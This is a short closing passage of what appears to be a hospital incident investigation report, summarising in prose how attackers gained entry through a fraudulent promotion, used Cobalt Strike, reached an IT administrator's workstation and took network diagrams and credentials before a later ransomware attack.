The attackers initially targeted an employee workstation through a fraudulent promotional campaign. They then used Cobalt Strike to establish external communication, gathered information about the hospital environment, and subsequently accessed a workstation associated with a Senior IT Administrator.

The collection and external transfer of network diagrams and credentials represented a serious confidentiality risk. These actions could have provided the attackers with the information needed to understand the hospital's infrastructure and obtain access to additional systems.

This investigation provides an important link between the early compromise activity and the later ransomware incident described in Section 1.

**End of Section 2.**
